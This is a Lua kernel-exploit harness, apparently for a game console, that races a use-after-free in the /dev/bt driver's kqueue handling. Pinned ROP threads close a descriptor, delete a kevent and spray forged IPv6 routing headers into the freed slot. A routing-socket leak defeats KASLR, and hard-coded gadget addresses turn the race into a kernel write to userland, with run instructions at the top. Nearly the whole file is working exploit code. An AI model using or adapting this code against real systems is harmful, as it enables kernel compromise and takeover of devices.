-- BT KNLIST UAF — umtx-grade race harness v2 (Finding 15). True cross-core co-release: a pinned
-- DESTROYER thread does close(fdB) (frees softc S) at the same signal a pinned TRIGGER thread bursts
-- EV_DELETE on K2 (f_detach onto S+0x20) and a pinned RECLAIM thread bursts forged RTHDR into the 512
-- bucket. On a won+reclaimed+SMAP-off fire the kernel writes MAGIC to userland W+0x130 (read from Lua).
-- Near-miss (hit on dtor-zeroed unreclaimed S) = NULL kl_lock -> CFI panic -> console reboot (accepted).
-- 0 wins AND 0 panics over many attempts => the race window is not being hit (influx serialization).
-- Run: python3 ../remote_lua_loader/payloads/send_lua.py 192.168.48.93 9026 btrace.lua
syscall.resolve({
  getpid=20, getuid=24, open=5, close=6, dup=41, kqueue=362, kevent=363,
  socket=97, setsockopt=105, nanosleep=240, sched_yield=331, write=4, recvfrom=29,
  thr_new=0x1c7, thr_exit=0x1af, cpuset_setaffinity=0x1e8,
})

local function num(x) if type(x)=="number" then return x end return x:tonumber() end
local function errs() if get_error_string then return tostring(get_error_string()) end return "?" end
local function zero(p,n) for i=0,n-1,8 do memory.write_qword(p+i,0) end end
local function hx(v) return string.format("0x%x", num(v)) end

-- ---------------- config ----------------
local ATTEMPTS   = 4000
local TRIG_BURST = 16
local RCLM_BURST = 16
local POOL_N     = 48
local L_RTHDR    = 424            -- ip6r_len=52 -> 512 bucket
local SLOT_WRITE = 0x8046c870     -- CFI slot -> write gadget 0x80d076d0
local MAGIC      = uint64("0x1337c0dedeadbeef")
local CORE_DEST, CORE_TRIG, CORE_RCLM = 1, 2, 3

-- ---------------- inline prim_thread ----------------
local prim_thread = {}; prim_thread.__index = prim_thread
function prim_thread.init()
  local setjmp = fcall(libc_addrofs.setjmp); local jb = memory.alloc(0x60); setjmp(jb)
  prim_thread.fpu = memory.read_dword(jb+0x40); prim_thread.mxcsr = memory.read_dword(jb+0x44)
  prim_thread.initialized = true
end
function prim_thread:prepare()
  local jb = memory.alloc(0x60)
  memory.write_qword(jb, gadgets["ret"]); memory.write_qword(jb+0x10, self.chain.stack_base)
  memory.write_dword(jb+0x40, prim_thread.fpu); memory.write_dword(jb+0x44, prim_thread.mxcsr)
  local ss, ts = 0x2000, 0x40
  self.args = memory.alloc(0x80); self.tidp = memory.alloc(8)
  local cpid=memory.alloc(8); local stk=memory.alloc(ss); local tls=memory.alloc(ts)
  memory.write_qword(self.args,      libc_addrofs.longjmp)
  memory.write_qword(self.args+0x8,  jb)
  memory.write_qword(self.args+0x10, stk);  memory.write_qword(self.args+0x18, ss)
  memory.write_qword(self.args+0x20, tls);  memory.write_qword(self.args+0x28, ts)
  memory.write_qword(self.args+0x30, self.tidp); memory.write_qword(self.args+0x38, cpid)
  self.ready=true
end
function prim_thread:new(chain) if not prim_thread.initialized then prim_thread.init() end
  chain:push_syscall(syscall.thr_exit, 0)
  return setmetatable({chain=chain}, prim_thread) end
function prim_thread:run()
  if not self.ready then self:prepare() end
  if num(syscall.thr_new(self.args, 0x68)) == -1 then error("thr_new: "..errs()) end
  self.tid = num(memory.read_qword(self.tidp)); return self.tid
end

local function rop_pin(chain, core)
  local mask = memory.alloc(0x10); memory.write_word(mask, bit32.lshift(1, core))
  chain:push_syscall(syscall.cpuset_setaffinity, 3, 1, -1, 0x10, mask)
end
local function rop_wait(chain, addr, op, val)
  chain:gen_loop(addr, op, val, function() chain:push_syscall(syscall.sched_yield) end)
end

function main()
  print(string.format("[BTR] pid=%d uid=%d fw=%s", num(syscall.getpid()), num(syscall.getuid()), tostring(FW_VERSION)))
  do local m=memory.alloc(0x10); memory.write_word(m, 1); syscall.cpuset_setaffinity(3,1,-1,0x10,m) end -- main core0

  -- ---- F12 leak -> slide ----
  local slide = (function()
    local AF_ROUTE,SOCK_RAW,AF_INET,AF_INET6=17,3,2,0x1c
    local fd=num(syscall.socket(AF_ROUTE,SOCK_RAW,0)); if not(fd>=0 and fd<0x10000) then return nil end
    local one=memory.alloc(4); memory.write_dword(one,1); syscall.setsockopt(fd,0xffff,0x40,one,4)
    local RTM_HDR=0x98; local dst,gm=RTM_HDR,RTM_HDR+0x10; local au=gm+0x100; local ml=au+0x100
    local msg=memory.alloc(ml); zero(msg,ml)
    memory.write_word(msg,ml); memory.write_byte(msg+2,5); memory.write_byte(msg+3,4)
    memory.write_dword(msg+0xc,0x1+0x8+0x40); memory.write_dword(msg+0x14,0x13371337)
    memory.write_byte(msg+dst,0x10); memory.write_byte(msg+dst+1,AF_INET); memory.write_dword(msg+dst+4,0x0100007f)
    memory.write_byte(msg+gm,0xff); memory.write_byte(msg+au,0xff); memory.write_byte(msg+au+1,AF_INET6)
    syscall.write(fd,msg,ml)
    local tsx=memory.alloc(0x10); memory.write_qword(tsx,0); memory.write_qword(tsx+8,10000000)
    local cap=0x800; local rep=memory.alloc(cap); local got=-1
    for _=1,6 do syscall.nanosleep(tsx,0); zero(rep,cap); got=num(syscall.recvfrom(fd,rep,cap,0x80,0,0)); if got>0 then break end end
    syscall.close(fd)
    if got<=0 then return nil end
    local a=-1; for i=RTM_HDR,got-2 do if num(memory.read_byte(rep+i))==0xff and num(memory.read_byte(rep+i+1))==AF_INET6 then a=i break end end
    if a<0 then return nil end
    local rlo=num(memory.read_dword(rep+a+0xa8)); local rhi=num(memory.read_dword(rep+a+0xac))
    local s=rlo-0x83b5c310
    if rhi==0xffffffff and s>0 and s%0x10000==0 then return s end
    return nil
  end)()
  if not slide then print("[BTR] F12 slide leak FAILED — abort"); return end
  local kl_slot = uint64(string.format("0xffffffff%08x", (SLOT_WRITE + slide) % 0x100000000))
  print(string.format("[BTR] slide=0x%x  kl_lock slot=%s", slide, hx(kl_slot)))

  -- ---- arming buffer U + detector W (userland write-back; SMAP-off test) ----
  local W = memory.alloc(0x200); zero(W,0x200)
  local U = memory.alloc(0x200); zero(U,0x200)
  memory.write_word (U+0x00, 0); memory.write_dword(U+0x48, 0)
  memory.write_qword(U+0x118, U); memory.write_qword(U+0x140, W); memory.write_qword(U+0x130, MAGIC)

  -- ---- forged RTHDR reclaim content (softc-relative) ----
  local sbuf = memory.alloc(L_RTHDR); zero(sbuf,L_RTHDR)
  memory.write_byte(sbuf+1, 52); memory.write_byte(sbuf+2, 0); memory.write_byte(sbuf+3, 26)
  memory.write_qword(sbuf+0x28, kl_slot); memory.write_qword(sbuf+0x30, kl_slot); memory.write_qword(sbuf+0x48, U)

  -- ---- reclaim pool ----
  local AF_INET6=0x1c; local pool={}
  for i=1,POOL_N do local f=num(syscall.socket(AF_INET6,2,0)); if not(f>=0 and f<0x10000) then break end; pool[#pool+1]=f end
  print("[BTR] reclaim pool="..#pool)
  if #pool<8 then print("[BTR] pool too small — abort"); return end

  local kq2=num(syscall.kqueue())
  local evadd=memory.alloc(32); local evdel=memory.alloc(32)
  local function mkev(p,flags) zero(p,32); memory.write_word(p+8,0xffff); memory.write_word(p+10,flags) end
  mkev(evadd,1); mkev(evdel,2)

  -- ---- signals ----
  local go=memory.alloc(8); memory.write_qword(go,0)
  local stop=memory.alloc(8); memory.write_qword(stop,0)
  local fdBcell=memory.alloc(8); memory.write_qword(fdBcell,0)
  local dD=memory.alloc(8); local dT=memory.alloc(8); local dR=memory.alloc(8)

  -- ---- DESTROYER thread: close(fdB) on release ----
  local dchain = ropchain(); rop_pin(dchain, CORE_DEST)
  dchain:gen_loop(stop,"==",0, function()
    rop_wait(dchain, go, "==", 0)
    dchain:push_syscall_raw(syscall.close, function() dchain:push_set_reg_from_memory("rdi", fdBcell) end)
    dchain:push_write_qword_memory(dD, 1)
    rop_wait(dchain, go, "~=", 0)
  end)
  local dthr = prim_thread:new(dchain)

  -- ---- TRIGGER thread: burst EV_DELETE(K2) on release ----
  local tchain = ropchain(); rop_pin(tchain, CORE_TRIG)
  tchain:gen_loop(stop,"==",0, function()
    rop_wait(tchain, go, "==", 0)
    for _=1,TRIG_BURST do tchain:push_syscall(syscall.kevent, kq2, evdel, 1, 0, 0, 0) end
    tchain:push_write_qword_memory(dT, 1)
    rop_wait(tchain, go, "~=", 0)
  end)
  local tthr = prim_thread:new(tchain)

  -- ---- RECLAIM thread: burst forged RTHDR on release ----
  local rchain = ropchain(); rop_pin(rchain, CORE_RCLM)
  rchain:gen_loop(stop,"==",0, function()
    rop_wait(rchain, go, "==", 0)
    for i=1,RCLM_BURST do rchain:push_syscall(syscall.setsockopt, pool[((i-1)%#pool)+1], 41, 51, sbuf, L_RTHDR) end
    rchain:push_write_qword_memory(dR, 1)
    rop_wait(rchain, go, "~=", 0)
  end)
  local rthr = prim_thread:new(rchain)

  print(string.format("[BTR] threads: dest=%d trig=%d rclm=%d — %d attempts", dthr:run(), tthr:run(), rthr:run(), ATTEMPTS))

  local O_RDWR=2
  local btpath=(function() local s="/dev/bt"; local p=memory.alloc(#s+1); for i=1,#s do memory.write_byte(p+i-1,s:byte(i)) end; memory.write_byte(p+#s,0); return p end)()

  local wins=0
  for att=1,ATTEMPTS do
    local fdA=num(syscall.open(btpath,O_RDWR,0))
    if fdA>=0 and fdA<0x10000 then
      local fdB=num(syscall.dup(fdA))
      if fdB>=0 and fdB<0x10000 then
        memory.write_dword(evadd, fdB); memory.write_dword(evdel, fdB)
        if num(syscall.kevent(kq2, evadd, 1, 0, 0, 0))==0 then
          memory.write_qword(W+0x130, 0)
          memory.write_qword(fdBcell, fdB)
          memory.write_qword(dD,0); memory.write_qword(dT,0); memory.write_qword(dR,0)
          syscall.close(fdA)                      -- S alive via fdB + K2
          memory.write_qword(go, 1)               -- CO-RELEASE: destroyer close ∥ trigger ∥ reclaim
          -- spin-wait for all three bursts done (bounded)
          local guard=0
          while (num(memory.read_qword(dD))==0 or num(memory.read_qword(dT))==0 or num(memory.read_qword(dR))==0) and guard<200000 do guard=guard+1 end
          memory.write_qword(go, 0)
          if num(memory.read_qword(W+0x130))==num(MAGIC) then
            wins=wins+1
            print(string.format("[BTR] *** WIN att=%d W+0x130=%s — gadget fired, SMAP off, cap-62 WRITE reachable ***", att, hx(memory.read_qword(W+0x130))))
            break
          end
        else syscall.close(fdB); syscall.close(fdA) end
      else syscall.close(fdA) end
    end
    if att % 500 == 0 then print(string.format("[BTR] ..att=%d wins=%d", att, wins)) end
  end

  memory.write_qword(stop,1); memory.write_qword(go,1)
  print(string.format("[BTR] done: attempts=%d wins=%d (survived, no panic)", ATTEMPTS, wins))
end
main()
